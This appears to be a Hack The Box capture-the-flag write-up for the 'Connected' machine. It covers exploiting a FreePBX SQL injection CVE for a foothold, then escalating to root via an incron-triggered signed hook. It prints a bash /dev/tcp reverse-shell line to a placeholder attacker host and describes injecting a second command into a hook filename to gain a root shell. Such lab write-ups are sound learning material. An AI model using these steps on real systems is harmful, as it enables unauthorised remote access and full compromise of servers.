---
title: Connected
tags:
  - HTB
  - Linux
  - Web
  - Easy
  - FreePBX
  - SQLi
  - Incron
---

# Connected

**Difficulty:** Easy · **OS:** Linux · **Techniques:** FreePBX CVE-2025-57819, reverse shell, incron privesc

## Recon

The target runs a web server (Apache) and SSH. The web app is FreePBX 16.0.40.7 - the open-source web GUI for Asterisk - confirmed via the admin panel.

## Foothold - CVE-2025-57819

FreePBX 16.0.40.7 is vulnerable to CVE-2025-57819, an unauthenticated SQL injection in the Endpoint Manager module. Exploiting it got me a webshell and the user flag, but the shell wasn't interactive.

### Hiccup: reverse shell not connecting

`bash -c 'bash -i >& /dev/tcp/<attacker>/2002 0>&1'` never called back, even though `bash -c ping` worked (confirmed with tcpdump). The fix was URL-encoding: the payload was being submitted through a GET parameter, so the special characters were getting mangled. After encoding it, the reverse shell came through as the `asterisk` user.

## Privilege escalation - incron

### The dead ends

- `asterisk` had no sudo rights; its only group was `asterisk`.
- A crontab ran `/usr/sbin/fwconsole` (mode 777), but the cron entries weren't root-owned, so that path would only run as `asterisk` - not a win.

### Finding the real trigger

I noticed a root job running every minute that checks the crontab via `/usr/sbin/crontab -l`. That led me to **incron** - an inotify-based cron running as root.

### The sysadmin_manager hook

Enumerating incron, the watched paths were writable by `asterisk`, and the trigger commands ran as root. Most rules used `IN_CLOSE_WRITE`; one triggered a `sysadmin_manager` script with a supplied filename. That script base64-decodes the filename, verifies a GPG signature, then executes it - and a filename of the form `api.fwconsole-commands.<payload>` mapped to an existing signed hook at `/var/www/html/admin/modules/api/hooks/fwconsole-commands`.

I built a command chain so `sysadmin_manager` would run:

```text
fwconsole-commands help; <reverse shell payload>
```

(`help` is a legitimate `fwconsole` command to pass the check; the reverse shell is the base64-encoded part.) Then I triggered it:

```bash
touch /var/spool/asterisk/incron/api.fwconsole-commands
```

This delivered a root reverse shell and the root flag.

## Takeaways

- A non-interactive webshell is still a foothold - fix the encoding, don't abandon it.
- Don't chase a 777 binary if the cron runs it as yourself; find the job that runs as root.
- Walk trigger chains end-to-end: watch path to trigger command to what that command executes and how it validates input.
